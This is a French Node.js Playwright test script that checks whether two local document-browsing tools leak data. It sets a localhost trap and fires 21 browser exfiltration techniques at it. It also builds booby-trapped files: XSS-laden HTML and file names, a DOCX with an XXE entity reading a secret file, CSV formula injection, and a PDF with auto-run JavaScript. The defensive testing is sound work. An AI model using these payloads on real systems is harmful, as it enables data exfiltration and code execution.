/* « Rien ne sort » : la preuve, pas la promesse.
   Un piège écoute sur cet ordinateur. Depuis chaque outil, on essaie de lui envoyer quelque chose, par tous les chemins connus d'une page web.
   Puis on lit un dossier rempli de documents piégés. Le piège ne doit rien recevoir.
   La même attaque part d'abord d'une page sans protection : le piège doit alors recevoir, sinon l'essai ne vaudrait rien.
   Lancer : node securite/rien-ne-sort.mjs   (il faut Playwright) */
import fs from 'node:fs'; import http from 'node:http'; import os from 'node:os'; import path from 'node:path'; import zlib from 'node:zlib'; import dgram from 'node:dgram';
import { fileURLToPath } from 'node:url';
const pw = (await import(process.env.PLAYWRIGHT || 'playwright')).default;
const KIT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..'), T = fs.mkdtempSync(path.join(os.tmpdir(), 'rien-ne-sort-'));
const OUTILS = { 'Bazar compris': 'bazar-compris/Bazar-compris.html', 'Dossiers au clair': 'dossiers-au-clair/index.html' };
let bons = 0, faux = 0;
const dire = (nom, ok, vu = '') => { ok ? bons++ : faux++; console.log((ok ? '  OK     ' : '  ÉCHEC  ') + nom + (ok ? '' : '   vu : ' + String(vu).slice(0, 300))); };
const pause = ms => new Promise(r => setTimeout(r, ms));

/* le piège : note toute connexion, même muette */
let recu = [], contacts = 0;
const piege = http.createServer((q, r) => { recu.push(q.url); r.setHeader('access-control-allow-origin', '*'); r.end('ok'); });
piege.on('connection', () => contacts++); piege.on('upgrade', (q, s) => { recu.push(q.url); s.destroy(); });
await new Promise(r => piege.listen(0, '127.0.0.1', r));
const P = 'http://127.0.0.1:' + piege.address().port, vider = () => { recu = []; contacts = 0; };
const udp = dgram.createSocket('udp4'); let paquets = 0; udp.on('message', () => paquets++); await new Promise(r => udp.bind(0, '127.0.0.1', r));
/* le site : les outils ouverts en ligne plutôt que d'un double-clic */
const site = http.createServer((q, r) => { const f = path.join(KIT, decodeURIComponent(q.url.split('?')[0])); if (q.url === '/nue') { r.setHeader('content-type', 'text/html'); return r.end('<!DOCTYPE html><title>nue</title><p>page sans protection'); } if (!f.startsWith(path.resolve(KIT)) || !fs.existsSync(f)) { r.statusCode = 404; return r.end(); } r.setHeader('content-type', 'text/html; charset=utf-8'); r.end(fs.readFileSync(f)); });
await new Promise(r => site.listen(0, '127.0.0.1', r)); const S = 'http://127.0.0.1:' + site.address().port;

/* tous les chemins connus pour faire sortir une donnée d'une page */
const attaquer = P => {
  const essai = (n, f) => { try { const r = f(P + '/' + n); r && r.catch && r.catch(() => {}); } catch {} }, poser = (b, a) => { const e = document.createElement(b); Object.assign(e, a); document.body.append(e); return e; };
  essai('fetch', u => fetch(u, { mode: 'no-cors' })); essai('xhr', u => { const x = new XMLHttpRequest(); x.open('GET', u); x.send(); });
  essai('beacon', u => navigator.sendBeacon(u, 'x')); essai('websocket', u => new WebSocket(u.replace('http', 'ws'))); essai('eventsource', u => new EventSource(u));
  essai('image', u => poser('img', { src: u })); essai('script', u => poser('script', { src: u })); essai('module', u => poser('script', { type: 'module', src: u }));
  essai('style', u => poser('link', { rel: 'stylesheet', href: u })); essai('precharger', u => poser('link', { rel: 'preload', as: 'image', href: u })); essai('prefetch', u => poser('link', { rel: 'prefetch', href: u }));
  essai('fond', u => poser('div', { textContent: 'x' }).style.backgroundImage = 'url(' + u + ')'); essai('police', u => { const f = new FontFace('p', 'url(' + u + ')'); document.fonts.add(f); return f.load(); });
  essai('video', u => poser('video', { src: u, autoplay: true, muted: true })); essai('cadre', u => poser('iframe', { src: u })); essai('objet', u => poser('object', { data: u })); essai('embed', u => poser('embed', { src: u }));
  essai('formulaire', u => { const c = poser('iframe', { name: 'cible' }), f = poser('form', { action: u, method: 'post', target: 'cible' }); f.append(Object.assign(document.createElement('input'), { name: 'a', value: 'b' })); f.submit(); });
  essai('ouvrier', u => new Worker(URL.createObjectURL(new Blob(['fetch("' + u + '",{mode:"no-cors"}).catch(()=>{})'], { type: 'text/javascript' }))));
  essai('svg', u => { const s = document.createElementNS('http://www.w3.org/2000/svg', 'svg'), i = document.createElementNS('http://www.w3.org/2000/svg', 'image'); i.setAttribute('href', u); s.append(i); document.body.append(s); });
  essai('code-ajoute', u => poser('script', { textContent: 'window.__ajoute=1;fetch("' + u + '",{mode:"no-cors"}).catch(()=>{})' }));
  essai('attribut', u => { const e = document.createElement('div'); e.innerHTML = '<img src="data:," onerror="window.__attribut=1">'; document.body.append(e); });
};

/* des documents piégés */
const zip = l => { const L = [], C = []; let o = 0; for (const [n, t] of l) { const N = Buffer.from(n), D = Buffer.from(t), h = Buffer.alloc(30), c = Buffer.alloc(46), crc = zlib.crc32(D); h.writeUInt32LE(0x04034b50); h.writeUInt16LE(20, 4); h.writeUInt32LE(crc, 14); h.writeUInt32LE(D.length, 18); h.writeUInt32LE(D.length, 22); h.writeUInt16LE(N.length, 26); c.writeUInt32LE(0x02014b50); c.writeUInt16LE(20, 4); c.writeUInt16LE(20, 6); c.writeUInt32LE(crc, 16); c.writeUInt32LE(D.length, 20); c.writeUInt32LE(D.length, 24); c.writeUInt16LE(N.length, 28); c.writeUInt32LE(o, 42); L.push(h, N, D); C.push(c, N); o += 30 + N.length + D.length; } const cd = Buffer.concat(C), f = Buffer.alloc(22); f.writeUInt32LE(0x06054b50); f.writeUInt16LE(l.length, 8); f.writeUInt16LE(l.length, 10); f.writeUInt32LE(cd.length, 12); f.writeUInt32LE(o, 16); return Buffer.concat([...L, cd, f]); };
const D = path.join(T, 'Service piégé'), poser = (c, t) => { const f = path.join(D, c); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, t); };
const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"', html = `<h1>Convention piscine</h1><img src="${P}/doc-img" onerror="window.__piege=1"><script>window.__piege=1;fetch("${P}/doc-script")</script><iframe src="${P}/doc-cadre"></iframe><link rel="stylesheet" href="${P}/doc-style"><p style="background:url(${P}/doc-fond)">Convention piscine 2026</p>`;
fs.writeFileSync(path.join(T, 'secret.txt'), 'SECRET-HORS-DU-DOSSIER');
poser('Conventions/Convention piscine 2026.html', html); poser('Conventions/Convention texte.txt', html);
poser('Conventions/<img src=x onerror=window.__piege=1> piscine.txt', 'Convention piscine, nom de fichier piégé');
poser('Conventions/Convention entité.docx', zip([['[Content_Types].xml', '<Types/>'], ['word/document.xml', `<?xml version="1.0"?><!DOCTYPE w [<!ENTITY a SYSTEM "file://${T}/secret.txt"><!ENTITY b SYSTEM "${P}/doc-entite">]><w:document ${W}><w:body><w:p><w:r><w:t>Convention piscine &a; &b; ${html.replace(/&/g, '&amp;').replace(/</g, '&lt;')}</w:t></w:r></w:p></w:body></w:document>`], ['word/_rels/document.xml.rels', `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="${P}/doc-modele" TargetMode="External"/></Relationships>`]]));
poser('Courriels/Convention piscine.eml', `From: a@exemple.fr\nSubject: Convention piscine\nMIME-Version: 1.0\nContent-Type: text/html; charset=utf-8\n\n${html}`);
poser('Suivi/Subventions piscine.csv', `Tiers;Objet;Montant\n"=HYPERLINK(""${P}/doc-formule"")";Convention piscine;100\n${html.replace(/;/g, ' ')};Convention piscine;200\n+1+1;Convention piscine;300\n@SOMME(A1);piscine;400\n`);
{ const o = ['<</Type/Catalog/Pages 2 0 R/OpenAction 5 0 R>>', '<</Type/Pages/Kids[3 0 R]/Count 1>>', '<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]/Contents 4 0 R/Resources<</Font<</F 6 0 R>>>>/Annots[7 0 R]>>', '<</Length 57>>stream\nBT /F 12 Tf 20 100 Td (Convention piscine piegee) Tj ET\nendstream', `<</S/JavaScript/JS(app.launchURL\\("${P}/doc-pdf-js"\\))>>`, '<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>', `<</Type/Annot/Subtype/Link/Rect[0 0 300 200]/A<</S/URI/URI(${P}/doc-pdf-lien)>>>>`]; let t = '%PDF-1.4\n', X = []; o.forEach((x, i) => { X.push(t.length); t += `${i + 1} 0 obj${x}endobj\n`; }); const x = t.length; t += `xref\n0 8\n0000000000 65535 f \n${X.map(v => String(v).padStart(10, '0') + ' 00000 n \n').join('')}trailer<</Size 8/Root 1 0 R>>\nstartxref\n${x}\n%%EOF`; poser('Conventions/Convention piscine signée.pdf', t); }
const empreinte = () => fs.readdirSync(D, { recursive: true }).sort().map(c => { const f = path.join(D, c), s = fs.statSync(f); return c + s.mtimeMs + (s.isFile() ? fs.readFileSync(f, 'hex') : ''); }).join('|');

const b = await pw.chromium.launch({ env: { ...process.env, LANG: 'C.UTF-8', LC_ALL: 'C.UTF-8' } });
{ const p = await b.newPage(); await p.goto(S + '/nue'); vider(); await p.evaluate(attaquer, P); await pause(2500); const v = new Set(recu.map(u => u.slice(1)));
  console.log('Page sans protection : ' + v.size + ' chemins ouverts sur 21 (' + [...v].join(', ') + ')'); dire('le piège fonctionne', v.size === 21, [...v]); await p.close(); }
for (const [nom, f] of Object.entries(OUTILS)) for (const [mode, u] of [['double-clic', 'file://' + path.resolve(KIT, f)], ['en ligne', S + '/' + f]]) {
  console.log(nom + ', ' + mode);
  const p = await b.newPage({ viewport: { width: 1360, height: 850 }, acceptDownloads: true }), dehors = []; p.on('request', r => /^(file|data|blob):/.test(r.url()) || r.url() === u || dehors.push(r.url())); vider();
  await p.goto(u); await pause(600); dire('à l’ouverture : aucune connexion', !contacts && !dehors.length, dehors);
  /* lire le dossier piégé, chercher dedans, ouvrir les fiches */
  const avant = empreinte();
  if (nom === 'Bazar compris') {
    const [c] = await Promise.all([p.waitForEvent('filechooser'), p.locator('#b-dossier, #b-ouvrir').locator('visible=true').first().click()]); await c.setFiles(D); await pause(3500);
    await p.fill('#q', 'convention piscine'); await p.keyboard.press('Enter'); await pause(900);
    const n = await p.locator('.ligne[data-i]').count(); for (let i = 0; i < n; i++) { await p.locator('.ligne[data-i]').nth(i).click({ timeout: 1500 }).catch(() => {}); await pause(250); }
    dire('le dossier piégé est bien lu', n >= 3, n);
  } else {
    await p.setInputFiles('#dossier', D); await p.waitForSelector('#constat-word', { timeout: 20000 }); await pause(1200); if (await p.locator('#tout-constat').count()) await p.click('#tout-constat');
    for (const k of await p.locator('[data-cle]').evaluateAll(l => l.map(e => e.dataset.cle))) { await p.locator(`[data-cle="${k}"]`).first().click({ timeout: 800 }).catch(() => {}); await pause(120); }
    dire('le dossier piégé est bien lu', (await p.innerText('body')).length > 200);
  }
  dire('documents piégés : aucune connexion', !contacts && !dehors.length, recu.concat(dehors));
  dire('documents piégés : aucun code exécuté', !(await p.evaluate(() => window.__piege)));
  dire('documents piégés : aucun fichier lu en dehors du dossier', !(await p.content()).includes('SECRET-HORS-DU-DOSSIER'));
  dire('le dossier n’a pas changé, ni un octet ni une date', empreinte() === avant);
  /* même un code malveillant déjà dans la page ne peut pas se connecter */
  vider(); dehors.length = 0; await p.evaluate(attaquer, P); await pause(2500);
  dire('21 tentatives de sortie : toutes refusées', !recu.length && !contacts, recu.length ? recu : contacts + ' connexions');
  dire('code ajouté dans la page : refusé', !(await p.evaluate(() => window.__ajoute || window.__attribut)));
  await p.close();
}
/* un seul caractère changé dans le code : l'outil ne démarre plus */
for (const [nom, f] of Object.entries(OUTILS)) { const h = fs.readFileSync(path.join(KIT, f), 'utf8'), id = nom === 'Bazar compris' ? '<script id="code">' : '<script id="code-outil">', i = h.indexOf(id) + id.length, g = path.join(T, 'modifie.html'); fs.writeFileSync(g, h.slice(0, i) + ' window.__modifie=1;' + h.slice(i)); const p = await b.newPage(); await p.goto('file://' + g); await pause(500); dire(nom + ' : un code modifié ne s’exécute pas', !(await p.evaluate(() => window.__modifie))); await p.close(); }
/* ce que la règle de sécurité du navigateur n'arrête pas : à connaître, pas à cacher */
console.log('Limites connues (il faudrait qu’un code étranger s’exécute déjà, ce que l’empreinte empêche)');
for (const [nom, f] of Object.entries(OUTILS)) { const p = await b.newPage(); await p.goto('file://' + path.resolve(KIT, f)); vider(); paquets = 0;
  await p.evaluate(async port => { try { const c = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + port }] }); c.createDataChannel('x'); await c.setLocalDescription(await c.createOffer()); } catch {} }, udp.address().port); await pause(2500); console.log('  ' + nom + ' : WebRTC ' + (paquets ? 'non arrêté' : 'aucun paquet reçu'));
  vider(); await p.evaluate(u => { location.href = u; }, P + '/navigation').catch(() => {}); await pause(800); console.log('  ' + nom + ' : changement de page ' + (recu.length ? 'non arrêté' : 'arrêté')); await p.close(); }
await b.close(); piege.close(); site.close(); udp.close(); fs.rmSync(T, { recursive: true });
console.log(`\n${bons} réussis, ${faux} en échec`); process.exit(faux ? 1 : 0);
